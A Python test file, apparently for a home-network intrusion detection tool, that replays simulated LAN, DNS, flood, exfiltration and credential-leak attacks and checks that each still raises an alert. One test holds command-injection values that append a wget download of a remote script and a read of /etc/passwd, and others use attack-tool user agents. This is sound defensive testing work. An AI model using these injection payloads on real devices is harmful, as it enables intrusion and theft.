"""
The detection corpus.
=====================
Every change that quiets a false alarm must leave the real attacks loud. This
file replays the attacks NetSentinel exists to catch, each of which must still
alert at no less than its severity, and the false alarms a week of 1.14 raised
on the owner's network, each of which must stay quiet. A change that silences
an attack fails here, whatever it was meant to fix.

Add an attack here when a rule is added, and a false alarm when one is fixed.
Addresses are made up or documentation ones; MACs are from the documentation
range 00:00:5e:00:53:xx; every credential is fake.
"""

import os
import shutil
import sys
import tempfile
import unittest
from types import SimpleNamespace

sys.path.insert(0, os.path.dirname(os.path.dirname(os.path.abspath(__file__))))
sys.path.insert(1, os.path.dirname(os.path.abspath(__file__)))  # tests/, for _test_support

import _test_support  # noqa: E402,F401
from _test_support import SCAPY_REAL, reset_config  # noqa: E402

from test_bacnet_mode import i_am  # noqa: E402
import test_beacon_tracker as beacons  # noqa: E402
import test_brute_force_logins as logins  # noqa: E402
from test_card_boundaries import apt_by_hash, card_post  # noqa: E402
from test_dga_names import (  # noqa: E402
    AFFILIATE_PAGE, GENERATED, ONEDRIVE_SYNC, READABLE, WEB_PAGES, dga_findings, random_names)
from test_dns_tunnel import encoded, query  # noqa: E402
import test_duplicate_frames as twice  # noqa: E402
from test_fourth_review import confirmed, who_is  # noqa: E402
from test_gateway_threats import EDGE, _GeoIP, cef  # noqa: E402
import test_ipv6_lan as v6  # noqa: E402
import test_lan_discovery_fetches as discovery  # noqa: E402
from test_lan_sweeps import syn, who_has  # noqa: E402
from test_lan_threats import arp, dhcp_payload, name_query, name_response, pkt  # noqa: E402
from test_ndp_spoof import neighbor_advert  # noqa: E402
from test_path_probes import tcp_traceroute, traceroute_pings  # noqa: E402
from test_remote_services import hello as tls_hello, lookup_of  # noqa: E402
import test_rule_defects as defects  # noqa: E402
import test_sensor_mode as mirror  # noqa: E402
from test_snmp_community import snmp, sweep  # noqa: E402
import test_tailscale_relays as tailscale  # noqa: E402
from test_third_review import T0, DAY, http_get, tcp, udp  # noqa: E402
from test_udp_roles import roles as udp_roles, seen as captured  # noqa: E402
from test_upload_history import engine as upload_engine, exfil, upload  # noqa: E402
from test_verifier_evidence import (GOOGLE, MICROSOFT, NOT_SIGNED, PROGRAM_FILES,  # noqa: E402
                                    SIGNED_GOOGLE, SIGNED_MICROSOFT, SYSTEM32, UNSIGNED,
                                    checked_bad_port, checked_connection, checked_upload,
                                    connect, engine as cloud_engine, hex_tunnel, resolve,
                                    scanner_list, shared_edge, _Feed as _C2Feed)

PC = '192.168.10.32'
GATEWAY = '192.168.10.1'
HA = '192.168.10.197'
METER = '192.168.10.132'
NAS = '192.168.10.21'
EVIL = '192.168.10.66'
GW_MAC, EVIL_MAC = '00:00:5e:00:53:01', '00:00:5e:00:53:66'
SITE = '203.0.113.80'
FAKE_TOKEN = 'Bearer not.a-real.token-for-tests-only'
_RANK = {'LOW': 0, 'MEDIUM': 1, 'HIGH': 2, 'CRITICAL': 3}


def sev(alert):
    return str(getattr(alert.severity, 'name', alert.severity))


class _Lan:
    """An IDS engine on a /24 with a known gateway, its LAN state in a temp folder."""

    def __init__(self, case):
        self.tmp = tempfile.mkdtemp(prefix='ns_corpus_')
        case.addCleanup(shutil.rmtree, self.tmp, True)
        self.env = SimpleNamespace(
            gateways=[GATEWAY], dhcp_servers=[GATEWAY], local_ips=[PC],
            local_subnet='192.168.10.0/24', is_known_cloud_domain=lambda d: False,
            is_cloud_hosting_domain=lambda d: False, is_gateway=lambda ip: ip == GATEWAY,
            is_configured_resolver=lambda ip: False, should_skip_ids=lambda *a, **k: False)
        self.state = os.path.join(self.tmp, 'lan_state.json')

    def engine(self):
        from src.ids_engine import IDSEngine
        from src.lan_threats import LanThreatMonitor
        alerts = []
        ids = IDSEngine(reset_config(), alert_callback=alerts.append, net_env=self.env)
        ids.lan = LanThreatMonitor(reset_config(), net_env=self.env, state_path=self.state)
        ids.lan.state['created'] = 0                       # the baseline is long over
        return ids, alerts


class _Pipeline:
    """Forensics, the app's forensics-to-alert step and its gateway, with an exposures list."""

    def __init__(self, registry=None, **forensics_options):
        from src.alert_verify import AlertVerifier
        from src.app import NetSentinelApp
        from src.exposures import ExposureRegistry
        from src.forensics import NetworkForensics
        self.forensics = NetworkForensics(**forensics_options)
        self.raised = []
        app = NetSentinelApp.__new__(NetSentinelApp)
        app.forensics, app.ids_engine, app.baseline_whitelist = self.forensics, None, None
        app._forensics_cred_cursor = app._forensics_sensitive_cursor = 0
        app._forensics_alerted_services, app._forensics_alerted_sensitive = set(), set()
        app._insecure_names_alerted, app._credentials_alerted = {}, {}
        app.alert_verifier = AlertVerifier(reset_config())
        app.exposures = registry if registry is not None else ExposureRegistry()
        app._emit_alert = self.raised.append
        app._alert_gateway = app._verified_alert_gateway
        self.app = app

    def feed(self, *packets):
        for p in packets:
            self.forensics.analyze_packet(p)
        self.app._check_forensics_alerts()
        return self.raised


# A PC that runs a building's controls, and its network.
BAS_PC, CONTROLLER, BAS_BROADCAST = '192.168.10.40', '192.168.10.141', '192.168.10.255'


def building_pipeline(mode):
    """_Pipeline on the building-controls PC, with bacnet.mode as given."""
    return _Pipeline(net_env=SimpleNamespace(local_ips={BAS_PC}), bacnet_mode=mode)


def bacnet(src, dst, payload, ts=T0):
    return udp(src, 47808, dst, 47808, payload, ts=ts)


def gateway_app(geoip=None):
    """The app's gateway with the real checker, for the UniFi gateway's IPS events."""
    from src.alert_verify import AlertVerifier
    from src.app import NetSentinelApp
    from src.exposures import ExposureRegistry
    from src.ids_engine import IDSEngine

    class _Manager:
        def get_alerts(self, limit=300):
            return []

    app = NetSentinelApp.__new__(NetSentinelApp)
    app.raised = []
    app.ids_engine = IDSEngine(reset_config())
    app.ids_engine.geoip = geoip
    app.alert_verifier = AlertVerifier(reset_config())
    app.baseline_whitelist, app.alert_manager = None, _Manager()
    app.exposures = ExposureRegistry()
    app._gateway_threats_seen = {}
    app._emit_alert = app.raised.append
    app._alert_gateway = app._verified_alert_gateway
    return app


class _Ja3Feed(_C2Feed):
    """The C2 feed, and abuse.ch's JA3 list with one malware fingerprint."""

    def check_ja3(self, ja3):
        return ({'feed': 'sslbl_ja3', 'malware': 'Trickbot', 'last_seen': '2019'}
                if ja3 == 'e7d705a3286e19ea42f587b344ee6865' else None)


def fingerprinted(server_name):
    """This PC's TLS client, with a listed fingerprint, naming server_name."""
    ids, alerts = cloud_engine(_Ja3Feed())
    ids.inspect_packet(pkt(src_ip=PC, dst_ip='93.184.1.60', src_port=50000, dst_port=443,
                           protocol='TCP', tls_ja3='e7d705a3286e19ea42f587b344ee6865',
                           tls_sni=server_name))
    return alerts


def bad_certificate(name):
    """A self-signed, expired certificate from a server this PC looked up as name."""
    from test_handshakes import make_cert
    server = '93.184.1.61'
    ids, alerts = cloud_engine()
    resolve(ids, name, address=server)
    ids.inspect_packet(pkt(src_ip=server, dst_ip=PC, src_port=443, dst_port=50000,
                           protocol='TCP', _tls_certs=(make_cert(),)))
    return alerts


def beacon_app(names=None, learning=False, claims=None, learned=()):
    """The app's BEACON check (test_beacon_tracker._App), judging names with
    the real list of cloud names. Addresses are 93.184.1.x there: Python counts
    the documentation ranges as private, and a beacon goes to a public one.
    `claims` are names only a TLS hello gave an address."""
    from test_verifier_evidence import cloud_env
    app = beacons._App(names=names, learning=learning, claims=claims, learned=learned)
    app.net_env = cloud_env()
    return app


def on_relay_map(app, *relays):
    """The engine knows these addresses from Tailscale's published relay map."""
    app.ids_engine.is_tailscale_relay = lambda ip: ip in relays
    return app


def checked_in(app, **kw):
    """A check-in a minute for two hours (unless told otherwise), then the rule."""
    end = beacons.check_ins(app.beacons, **kw)
    app._check_beacons(end)
    return app.alerts


def ping_engine():
    from src.ids_engine import IDSEngine
    alerts = []
    return IDSEngine(reset_config(), alert_callback=alerts.append), alerts


def ping(ids, src, dst, ts, icmp_type=8):
    ids.inspect_packet(pkt(ts=ts, src_ip=src, dst_ip=dst, protocol='ICMP',
                           icmp_type=icmp_type, payload_size=56))


def as_alerts(findings):
    """IOC findings in the shape assertRaised reads."""
    return [SimpleNamespace(rule_id=f['rule_id'], severity=f['severity'], title=f['title'])
            for f in findings]


class _HostingGeoIP:
    """Owners for made-up public addresses: the second octet picks the company."""

    def lookup(self, ip):
        owner = {151: (64496, 'Example Hosting GmbH'), 152: (64497, 'Example Hosting'),
                 153: (64498, 'Shells Ltd'), 154: (64499, 'Rack Servers, Inc.'),
                 155: (64500, 'Deft Example')}.get(int(ip.split('.')[1]))
        return {'asn': owner[0], 'as_org': owner[1]} if owner else {}


def bulk_upload(ids, mb, ts, dst='93.184.216.34', process='sync.exe', pieces=40):
    """mb in an hour, as sampled packets: each stands for sample_weight like it."""
    weight = int(mb * 1024 * 1024 / 1460 / pieces)
    for i in range(pieces):
        p = tcp(PC, 41641, dst, 443, b'\x00' * 1460, ts=ts + i * 90)
        p.process_name, p.sample_weight = process, weight
        ids.inspect_packet(p)


def dns_answer(ids, name, answers, ttl, ts):
    p = pkt(ts=ts, src_ip=GATEWAY, dst_ip=PC, src_port=53, dst_port=51000, protocol='UDP',
            dns_query=name, dns_rcode=0, dns_answers=tuple(answers), dns_ttl=ttl, length=90)
    ids.inspect_packet(p)


# The devices on the owner's network that talk: 192.168.10.100 to .139.
TALKING = [f'192.168.10.{i}' for i in range(100, 140)]


def listened(lan):
    """An engine that has heard the network for ten minutes, and the time after."""
    ids, alerts = lan.engine()
    for i, ip in enumerate(TALKING):
        ids.inspect_packet(arp(ip, f'00:00:5e:00:53:{i + 0x80:02x}', ts=T0 + i,
                               target=GATEWAY, op=1))
    ids.inspect_packet(arp(GATEWAY, GW_MAC, ts=T0 + 600, target=PC))
    return ids, alerts, T0 + 600


def ha_token_request():
    body = b'{}'
    request = ('POST /api/states/sensor.pc HTTP/1.1\r\nHost: homeassistant.local:8123\r\n'
               f'Authorization: {FAKE_TOKEN}\r\nContent-Length: {len(body)}\r\n\r\n').encode() + body
    return tcp(PC, 39453, HA, 8123, request, server=8123)


# ═══════════════════════════════════════════════════════════════════════════
#  Attacks: each must still alert, at no less than its severity
# ═══════════════════════════════════════════════════════════════════════════

class TestAttacksStillAlert(unittest.TestCase):

    def assertRaised(self, alerts, rule, at_least, title=None):
        hits = [a for a in alerts if a.rule_id == rule and (title is None or title in a.title)]
        self.assertTrue(hits, f'{rule} was not raised: {[a.rule_id for a in alerts]}')
        best = max(_RANK[sev(a)] for a in hits)
        self.assertGreaterEqual(best, _RANK[at_least], f'{rule} below {at_least}')
        return hits

    def test_someone_impersonating_the_gateway(self):
        lan = _Lan(self)
        ids, _ = lan.engine()
        ids.inspect_packet(arp(GATEWAY, GW_MAC, target=PC))
        ids.lan.save(force=True)
        ids, alerts = lan.engine()
        ids.inspect_packet(arp(GATEWAY, EVIL_MAC, target=PC))
        self.assertRaised(alerts, 'ARP-SPOOF', 'CRITICAL')

    def test_a_rogue_dhcp_server(self):
        ids, alerts = _Lan(self).engine()
        offer = dhcp_payload(2, EVIL)
        ids.inspect_packet(pkt(protocol='UDP', src_ip=EVIL, dst_ip='255.255.255.255',
                               src_port=67, dst_port=68, src_mac=EVIL_MAC,
                               _raw_payload=offer, payload_size=len(offer)))
        self.assertRaised(alerts, 'ROGUE-DHCP', 'HIGH')

    def test_mitm6_on_a_network_that_never_had_ipv6(self):
        """The first IPv6 router and DHCPv6 server this network has ever seen,
        long after the baseline: they used to be learned in silence, because
        none was known."""
        ids, alerts = _Lan(self).engine()
        ids.inspect_packet(v6.advert(v6.EVIL_V6, EVIL_MAC))
        ids.inspect_packet(v6.dhcpv6_reply(v6.EVIL_V6, EVIL_MAC))
        self.assertRaised(alerts, 'ROGUE-RA', 'HIGH')
        self.assertRaised(alerts, 'ROGUE-DHCPV6', 'HIGH')

    @unittest.skipUnless(SCAPY_REAL, 'real scapy unavailable')
    def test_a_router_advertisement_behind_extension_headers(self):
        """How RA Guard on a switch is got round; the capture typed it "IPv6/Other"."""
        from scapy.all import ICMPv6ND_RA, IPv6, IPv6ExtHdrDestOpt, IPv6ExtHdrHopByHop, Ether
        from src.capture import CaptureEngine
        ids, alerts = _Lan(self).engine()
        frame = Ether(src=EVIL_MAC, dst='33:33:00:00:00:01') / \
            IPv6(src=v6.EVIL_V6, dst='ff02::1') / IPv6ExtHdrHopByHop() / IPv6ExtHdrDestOpt() / \
            ICMPv6ND_RA()
        ids.inspect_packet(CaptureEngine(reset_config())._extract_packet_info(Ether(bytes(frame))))
        self.assertRaised(alerts, 'ROGUE-RA', 'HIGH')

    def test_responder_answering_everyones_names(self):
        ids, alerts = _Lan(self).engine()
        for name in ('fileserver', 'wpad', 'printer', 'intranet'):
            q = name_query([name])
            ids.inspect_packet(pkt(protocol='UDP', src_ip=PC, dst_ip='224.0.0.252',
                                   src_port=50000, dst_port=5355, src_mac='00:00:5e:00:53:32',
                                   _raw_payload=q, payload_size=len(q)))
            a = name_response([name], EVIL)
            ids.inspect_packet(pkt(protocol='UDP', src_ip=EVIL, dst_ip=PC, src_port=5355,
                                   dst_port=50000, src_mac=EVIL_MAC,
                                   _raw_payload=a, payload_size=len(a)))
        self.assertRaised(alerts, 'NAME-POISONING', 'HIGH')

    def test_a_dns_tunnel(self):
        from src.ids_engine import IDSEngine
        alerts = []
        ids = IDSEngine(reset_config(), alert_callback=alerts.append)
        ids.inspect_packet(query(PC, f'{encoded(40)}.t.tunnel-domain.example'))
        self.assertRaised(alerts, 'DNS-TUNNEL', 'MEDIUM')

    def test_a_dns_tunnel_whose_names_start_like_a_cdns(self):
        """"[LIKELY SAFE]" LOW: 52 hex characters of data with "v1." in front."""
        from src.ids_engine import IDSEngine
        for prefix in ('', 'v1.', 'us.', 'cdn-eu.'):
            with self.subTest(prefix=prefix):
                alerts = []
                ids = IDSEngine(reset_config(), alert_callback=alerts.append)
                ids.inspect_packet(query(PC, hex_tunnel(prefix)))
                self.assertRaised(verified(alerts), 'DNS-TUNNEL', 'HIGH')

    def test_a_backdoor_connection_from_a_program_named_like_a_browser(self):
        """"[LIKELY SAFE]" LOW for anything named chrome.exe, svchost.exe or
        system, signed or not."""
        for process, signature in (('chrome.exe', None), ('svchost.exe', None),
                                   ('chrome.exe', UNSIGNED)):
            with self.subTest(process=process, signature=signature):
                alert, _ = checked_bad_port(process, signature=signature,
                                            connection=(process, 4242))
                self.assertRaised([alert], 'BAD-PORT', 'HIGH')

    def test_a_port_scan(self):
        from src.ids_engine import IDSEngine
        alerts = []
        ids = IDSEngine(reset_config(), alert_callback=alerts.append)
        for i in range(20):
            ids.inspect_packet(tcp(EVIL, 40000 + i, NAS, 20 + i * 7, flags='S', ts=T0 + i))
        self.assertRaised(alerts, 'PORT-SCAN', 'MEDIUM')

    def test_an_unknown_program_uploading_somewhere_new(self):
        ids, alerts = upload_engine()
        upload(ids, 1.2, process='svch0st.exe')
        [alert] = exfil(alerts)
        self.assertEqual(sev(alert), 'HIGH')
        self.assertTrue(alert.evidence['first_large_upload'])

    def test_a_routine_upload_ten_times_its_usual(self):
        ids, alerts = upload_engine()
        upload(ids, 1.2)
        upload(ids, 1.2, ts=T0 + DAY)
        upload(ids, 12.5, ts=T0 + 2 * DAY)
        self.assertEqual(len(exfil(alerts)), 2)

    def test_uploads_growing_a_little_under_four_times_a_day(self):
        """131 GB in six days and no alert: each day under four times the last,
        the first of them under the floor."""
        ids, alerts = upload_engine(floor_mb=100)
        for day, mb in enumerate((99, 390, 1550, 6190, 24700, 98000)):
            bulk_upload(ids, mb, T0 + day * DAY)
        self.assertEqual([round(a.evidence['threshold_mb']) for a in exfil(alerts)],
                         [100, 1024, 10240])
        self.assertEqual({sev(a) for a in exfil(alerts)}, {'HIGH'})

    def test_a_large_upload_after_a_day_under_the_floor(self):
        ids, alerts = upload_engine(floor_mb=100)
        bulk_upload(ids, 90, T0)
        bulk_upload(ids, 350, T0 + DAY)
        [alert] = exfil(alerts)
        self.assertTrue(alert.evidence['first_large_upload'])

    def test_an_upload_to_the_attackers_own_cloud_drive(self):
        """"[FALSE POSITIVE]" LOW on the destination's name alone: an unsigned
        program's 4 GB to Dropbox, rclone's 6 GB to a CloudFront endpoint,
        PowerShell's 900 MB to Discord's CDN, curl's 3 GB to GitHub's."""
        for process, mb, name, signature in (
                ('updater_x.exe', 4000, 'www.dropbox.com', UNSIGNED),
                ('rclone.exe', 6000, 'd1a2b3c4example.cloudfront.net', UNSIGNED),
                ('powershell.exe', 900, 'media.discordapp.net', MICROSOFT),
                ('curl.exe', 3000, 'objects.githubusercontent.com', MICROSOFT),
                ('Unknown', 150, 'drive.google.com', None)):
            with self.subTest(process=process):
                alert = checked_upload(process, mb, name, signature=signature)
                self.assertRaised([alert], 'DATA-EXFIL', 'HIGH')
                self.assertNotIn('FALSE_POSITIVE',
                                 alert.evidence['alert_verification']['verdict'])

    def test_an_upload_marked_real_is_not_learnt(self):
        ids, alerts = upload_engine()
        upload(ids, 1.2, process='rclone.exe')
        ids.uploads.hold('rclone.exe', '93.184.216.34')
        upload(ids, 1.2, process='rclone.exe', ts=T0 + DAY)
        self.assertEqual(len(exfil(alerts)), 2)

    def test_an_attack_tools_user_agent(self):
        from src.forensics import NetworkForensics
        f = NetworkForensics()
        f.analyze_packet(tcp(EVIL, 50000, NAS, 80, http_get(NAS, '/', 'sqlmap/1.8'), server=80))
        [item] = [d for d in f.sensitive_data if d['data_type'] == 'Suspicious User Agent']
        self.assertEqual(item['risk'], 'CRITICAL')
        self.assertEqual(item['evidence']['matched'], 'sqlmap')

    def test_an_attack_tool_named_in_brackets_or_before_a_dash(self):
        """Names are matched as whole words now: these are how Nikto and DirBuster
        send theirs."""
        from src.forensics import NetworkForensics
        f = NetworkForensics()
        for i, agent in enumerate(('Mozilla/5.00 (Nikto/2.1.6) (Evasions:None) (Test:Port Check)',
                                   'DirBuster-1.0-RC1 (http://www.owasp.org/index.php/'
                                   'Category:OWASP_DirBuster_Project)')):
            f.analyze_packet(tcp(f'192.168.10.{66 + i}', 50000, NAS, 80,
                                 http_get(NAS, '/', agent), server=80, ts=T0 + i))
        self.assertEqual([(d['risk'], d['evidence']['matched']) for d in f.sensitive_data
                          if d['data_type'] == 'Suspicious User Agent'],
                         [('CRITICAL', 'nikto'), ('CRITICAL', 'dirbuster')])

    def test_a_command_injection_in_a_request(self):
        """Read in the request target and a posted form's fields, not the headers."""
        from src.forensics import NetworkForensics
        f = NetworkForensics()
        form = b'ping_ip=127.0.0.1;wget+http://203.0.113.9/x.sh'
        for i, request in enumerate((
                http_get(NAS, '/ping?host=127.0.0.1;cat+/etc/passwd', 'curl/8.5.0'),
                (f'POST /apply.cgi HTTP/1.1\r\nHost: {NAS}\r\nUser-Agent: curl/8.5.0\r\n'
                 'Content-Type: application/x-www-form-urlencoded\r\n'
                 f'Content-Length: {len(form)}\r\n\r\n').encode() + form)):
            f.analyze_packet(tcp(f'192.168.10.{70 + i}', 50000, NAS, 80, request,
                                 server=80, ts=T0 + i))
        self.assertEqual([(d['risk'], d['evidence']['matched']) for d in f.sensitive_data
                          if d['data_type'] == 'HTTP Attack Pattern'],
                         [('CRITICAL', 'Command injection attempt')] * 2)

    def test_automation_after_the_browsers_own_job(self):
        from src.forensics import NetworkForensics
        f = NetworkForensics()
        edge = ('Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like '
                'Gecko) HeadlessChrome/158.0.0.0 Safari/537.36 Edg/158.0.0.0')
        f.analyze_packet(tcp(PC, 50000, SITE, 80, http_get('edge.microsoft.com', '/', edge),
                             server=80))
        f.analyze_packet(tcp(PC, 50001, SITE, 80, http_get('bank.example.com', '/', edge),
                             server=80, ts=T0 + 1))
        self.assertEqual([d['evidence']['host'] for d in f.sensitive_data
                          if d['data_type'] == 'Suspicious User Agent'], ['bank.example.com'])

    def test_a_plaintext_ftp_login(self):
        raised = _Pipeline().feed(tcp(PC, 50000, NAS, 21, b'USER demo\r\n', server=21),
                                  tcp(PC, 50000, NAS, 21, b'PASS example-only\r\n', server=21,
                                      ts=T0 + 1))
        hits = self.assertRaised(raised, 'FORENSICS-CREDENTIAL', 'HIGH')
        self.assertTrue(all(a.evidence['exposure']['why'] == 'new' for a in hits))

    def test_an_admin_page_on_a_port_that_also_serves_discovery(self):
        """UPnP and WSD fetches are not a service; anything else asked of the
        same host and port is."""
        for port in (2869, 5357):
            with self.subTest(port=port):
                pipeline = _Pipeline()
                host = f'{NAS}:{port}'
                for n in range(6):
                    for path, agent in (('/rootDesc.xml', discovery.UPNP_AGENT),
                                        ('/admin/login', None)):
                        pipeline.forensics.analyze_packet(tcp(
                            PC, 50000 + n, NAS, port, http_get(host, path, agent),
                            server=port, ts=T0 + n * 60))
                self.assertRaised(pipeline.feed(), 'FORENSICS-INSECURE-SVC', 'LOW')

    def test_a_login_form_posted_over_plain_http(self):
        body = b'user=demo&password=example-only-pw'
        post = http_get('printer.example:8090', '/login', method='POST', body=body)
        hits = self.assertRaised(_Pipeline().feed(tcp(PC, 50100, NAS, 8090, post, server=8090)),
                                 'FORENSICS-CREDENTIAL', 'HIGH')
        self.assertEqual(hits[0].evidence['protocol'], 'HTTP Form')

    def test_a_plaintext_telnet_login(self):
        """The server's prompt, then the client's keys: the login is what is typed."""
        packets = [tcp(NAS, 23, PC, 50000, b'nas login: ', server=23)]
        packets += [tcp(PC, 50000, NAS, 23, bytes([key]), server=23, ts=T0 + 1 + i / 10)
                    for i, key in enumerate(b'demo\r')]
        packets += [tcp(NAS, 23, PC, 50000, b'\r\nPassword: ', server=23, ts=T0 + 2),
                    tcp(PC, 50000, NAS, 23, b'example-only\r\n', server=23, ts=T0 + 3)]
        self.assertRaised(_Pipeline().feed(*packets), 'FORENSICS-CREDENTIAL', 'HIGH')

    def test_a_device_that_answers_the_default_write_community(self):
        raised = _Pipeline().feed(udp(PC, 50001, METER, 161, snmp(b'private')),
                                  udp(METER, 161, PC, 50001, snmp(b'private', 0xa2),
                                      ts=T0 + 0.01))
        [answer] = self.assertRaised(raised, 'FORENSICS-CREDENTIAL', 'HIGH',
                                     title="Device answers SNMP's default community")
        self.assertEqual(answer.evidence['severity_before_exposure_cap'], 'CRITICAL')

    def test_a_bacnet_write_from_another_computer(self):
        """On the building-controls PC, its own writes are routine; anyone else's is not."""
        for mode in ('watch', 'workstation'):
            raised = building_pipeline(mode).feed(
                bacnet(EVIL, CONTROLLER, confirmed(service=15, invoke=1)))
            self.assertRaised(raised, 'FORENSICS-SENSITIVE-DATA', 'HIGH', title='BACnet WRITE')

    def test_a_card_number_posted_over_plain_http(self):
        raised = _Pipeline().feed(card_post())
        self.assertRaised(raised, 'FORENSICS-SENSITIVE-DATA', 'HIGH', title='Credit Card')

    def test_a_card_number_after_an_order_number(self):
        """Every card-shaped number is Luhn-checked, not only the first."""
        body = b'order=4000000000000001&cardnumber=4111111111111111&cvv=123'
        raised = _Pipeline().feed(tcp(PC, 50414, SITE, 80,
                                      http_get('shop.example', '/checkout', method='POST',
                                               body=body), server=80))
        self.assertRaised(raised, 'FORENSICS-SENSITIVE-DATA', 'HIGH', title='Credit Card')

    def test_an_openssh_private_key_sent_in_the_clear(self):
        raised = _Pipeline().feed(tcp(PC, 50000, NAS, 21,
                                      b'-----BEGIN OPENSSH PRIVATE KEY-----\nAAAA\n',
                                      server=21))
        self.assertRaised(raised, 'FORENSICS-SENSITIVE-DATA', 'HIGH', title='Private Key')

    def test_a_redis_that_answers_anyone(self):
        """Judged on a connection seen from its start: one open before capture
        started authenticated where nobody saw it."""
        get = b'*2\r\n$3\r\nGET\r\n$3\r\nkey\r\n'
        raised = _Pipeline().feed(tcp(PC, 50000, NAS, 6379, flags='S', server=6379),
                                  tcp(PC, 50000, NAS, 6379, get, server=6379),
                                  tcp(NAS, 6379, PC, 50000, b'$5\r\nvalue\r\n', server=6379,
                                      ts=T0 + 0.01))
        self.assertRaised(raised, 'FORENSICS-SENSITIVE-DATA', 'HIGH', title='Redis No Auth')

    def test_a_building_controller_reset_from_anywhere(self):
        raised = building_pipeline('workstation').feed(
            bacnet(BAS_PC, CONTROLLER, confirmed(service=20, invoke=2)))
        self.assertRaised(raised, 'FORENSICS-SENSITIVE-DATA', 'HIGH', title='BACnet RESET')

    def test_a_ping_flood_at_one_host(self):
        ids, alerts = ping_engine()
        for i in range(1500):
            ping(ids, '198.51.100.9', PC, T0 + i * 0.005)
        self.assertRaised(alerts, 'ICMP-FLOOD', 'HIGH')

    def test_an_unreachable_flood(self):
        """BlackNurse: ICMP errors by the thousands a second, at a firewall's CPU."""
        ids, alerts = ping_engine()
        for i in range(4000):
            ping(ids, '198.51.100.9', PC, T0 + i * 0.0005, icmp_type=3)
        self.assertRaised(alerts, 'ICMP-FLOOD', 'HIGH')

    def test_a_syn_flood_from_this_network(self):
        ids, alerts = ping_engine()
        for i in range(800):
            ids.inspect_packet(pkt(ts=T0 + i * 0.01, src_ip=PC, src_port=20000 + i,
                                   dst_ip='45.60.10.114', dst_port=443, protocol='TCP',
                                   flags='S', ttl=128))
        self.assertRaised(alerts, 'SYN-FLOOD', 'CRITICAL')

    def test_a_syn_flood_from_forged_sources(self):
        """Every SYN from an address of its own: each source was under its bar."""
        ids, alerts = defects.engine()
        for i in range(8000):
            ids.inspect_packet(defects.syn(defects.made_up(i * 7919), NAS, T0 + i / 4000))
        [alert] = self.assertRaised(alerts, 'SYN-FLOOD-TARGET', 'CRITICAL')
        self.assertEqual(alert.evidence['target_ip'], NAS)

    def test_a_dga_burst(self):
        """Generated names, including under co.uk and a dynamic-DNS provider."""
        self.assertRaised(as_alerts(dga_findings(GENERATED)), 'IOC-DGA', 'HIGH')

    def test_a_dga_of_the_usual_lengths(self):
        """Eight to twelve letters: under fourteen, entropy could never reach its bar."""
        for length in (8, 10, 12):
            self.assertRaised(as_alerts(dga_findings(random_names(20, length))), 'IOC-DGA',
                              'HIGH')

    def test_fast_flux_on_home_machines(self):
        """Three addresses an answer, never the same twice, all over the internet."""
        ids, alerts = ping_engine()
        for i in range(6):
            answer = [f'{70 + i * 3 + k}.{20 + k}.{i}.9' for k in range(3)]
            dns_answer(ids, 'pharma.example', answer, 60, T0 + i * 60)
        self.assertRaised(alerts, 'DNS-FAST-FLUX', 'HIGH')

    def test_a_ping_sweep_of_the_network(self):
        ids, alerts = ping_engine()
        for i in range(2, 100):
            ping(ids, EVIL, f'192.168.10.{i}', T0 + i * 0.02)
        self.assertRaised(alerts, 'PING-SWEEP', 'MEDIUM')

    def test_an_exploit_the_gateway_caught(self):
        from src.syslog_receiver import parse
        app = gateway_app(geoip=_GeoIP())
        app._gateway_threat(parse(cef(
            event='Threat Detected', act='allowed', risk='high', policy='Exploits',
            src='5.5.5.5', dst=NAS, spt=54012, dpt=8080, proto='TCP',
            signature=('UNIFIipsSignature', 'ET EXPLOIT Example RCE Attempt'),
            signature_id=('UNIFIipsSignatureId', '2034647'))))
        [alert] = self.assertRaised(app.raised, 'UNIFI-IPS', 'HIGH')
        self.assertEqual(alert.evidence['alert_verification']['verdict'], 'LIKELY_THREAT')

    def test_a_listed_attacker_on_a_shared_edge_reaching_in(self):
        from src.ids_engine import IDSEngine

        class Intel:
            def check_ip(self, ip):
                return ({'feed': 'cins_army', 'category': 'Active Attacker',
                         'description': 'x', 'attacker_feed': True} if ip == EDGE else None)

            def check_domain(self, domain):
                return None

        alerts = []
        ids = IDSEngine(reset_config(), alert_callback=alerts.append, threat_intel=Intel())
        ids.geoip = _GeoIP()
        ids.inspect_packet(pkt(src_ip=EDGE, src_port=50000, dst_ip=PC, dst_port=3389,
                               protocol='TCP', flags='S'))
        self.assertRaised(alerts, 'THREAT-INTEL-IP', 'HIGH')

    def test_a_c2_server_reached_by_its_cloud_machines_name(self):
        """LOW "Shared Cloud IP in Threat Feed, probably a false positive": the
        name under amazonaws.com is whoever rented the machine."""
        ids, alerts = cloud_engine()
        resolve(ids, 'ec2-203-0-113-66.compute-1.amazonaws.com')
        connect(ids)
        self.assertRaised(verified(alerts), 'THREAT-INTEL-IP', 'CRITICAL',
                          title='Known Malicious IP')

    def test_a_script_host_with_a_connection_open_to_a_c2_server(self):
        """"[FALSE POSITIVE]" LOW at 90%: rundll32.exe is Microsoft's and in
        System32, which says nothing about what it was handed to run. The same
        for a browser, whose signature says who made it."""
        for process, signature, folder in (('rundll32.exe', SIGNED_MICROSOFT, SYSTEM32),
                                           ('powershell.exe', SIGNED_MICROSOFT, SYSTEM32),
                                           ('chrome.exe', SIGNED_GOOGLE, PROGRAM_FILES)):
            with self.subTest(process=process):
                alert = checked_connection(self, process, signature, folder)
                self.assertRaised([alert], 'IOC-ACTIVE-THREAT', 'CRITICAL')

    @unittest.skipUnless(SCAPY_REAL, 'real scapy unavailable')
    def test_a_spoofer_on_an_adapter_that_delivers_every_frame_three_times(self):
        """The capture drops the adapter's copies (capture.DuplicateFrames), not
        the claim made again two seconds later."""
        ids, alerts = _Lan(self).engine()
        for info in twice.captured(twice.capture_engine(), twice.plug_then(claims=2)):
            ids.inspect_packet(info)
        self.assertRaised(alerts, 'ARP-SPOOF', 'HIGH')

    @unittest.skipUnless(SCAPY_REAL, 'real scapy unavailable')
    def test_a_flood_of_one_syn_frame_over_and_over(self):
        """1,000 a second, byte for byte the same: thinned as copies are, and
        still far over the rule's 300 in ten seconds."""
        ids, alerts = ping_engine()
        one = twice.syn()
        for info in twice.captured(twice.capture_engine(),
                                   [(one, T0 + i * 0.001) for i in range(2000)]):
            ids.inspect_packet(info)
        self.assertRaised(alerts, 'SYN-FLOOD', 'CRITICAL')

    def test_a_malware_fingerprint_naming_a_host_anyone_can_have(self):
        """Not raised: the JA3 rule was skipped for any cloud name in the TLS
        hello, and the client names whatever it likes there, a CloudFront
        endpoint or a bucket included."""
